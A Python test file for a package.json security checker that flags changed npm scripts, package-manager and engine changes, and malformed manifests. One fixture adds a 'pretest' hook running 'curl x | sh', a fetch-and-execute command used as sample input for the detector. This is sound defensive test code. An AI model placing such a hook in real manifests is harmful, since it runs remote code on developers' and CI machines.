import json
from typing import Any

from ddra.security.reasons import Reason
from ddra.security.scripts_check import check

BASE: dict[str, Any] = {
    "name": "app",
    "scripts": {"test": "node --test", "lint": "eslint ."},
    "engines": {"node": ">=20"},
    "packageManager": "npm@11.0.0",
    "dependencies": {"glob": "^9.0.0"},
}


def pkg(**changes: Any) -> bytes:
    return json.dumps({**BASE, **changes}).encode()


def codes(head: bytes, base: bytes | None = None) -> list[Reason]:
    return [f.code for f in check(pkg() if base is None else base, head)]


def test_dependency_bump_only_is_clean() -> None:
    assert codes(pkg(dependencies={"glob": "^10.0.0"})) == []


def test_key_order_does_not_matter() -> None:
    assert codes(pkg(scripts={"lint": "eslint .", "test": "node --test"})) == []


def test_changed_scripts_are_flagged() -> None:
    found = check(pkg(), pkg(scripts={"test": "exit 0", "lint": "eslint ."}))
    assert [f.code for f in found] == [Reason.SCRIPTS_CHANGED]
    assert "test" in found[0].detail


def test_added_pretest_is_flagged() -> None:
    assert codes(pkg(scripts={**BASE["scripts"], "pretest": "curl x | sh"})) == [Reason.SCRIPTS_CHANGED]


def test_package_manager_and_engines_are_flagged() -> None:
    head = pkg(packageManager="yarn@4.0.0", engines={"node": ">=18"})
    assert codes(head) == [Reason.PACKAGE_MANAGER_CHANGED, Reason.ENGINES_CHANGED]


def test_malformed_package_json_is_a_finding() -> None:
    assert codes(b"{") == [Reason.PACKAGE_JSON_MALFORMED]
    assert codes(pkg(), base=b'"string"') == [Reason.PACKAGE_JSON_MALFORMED]
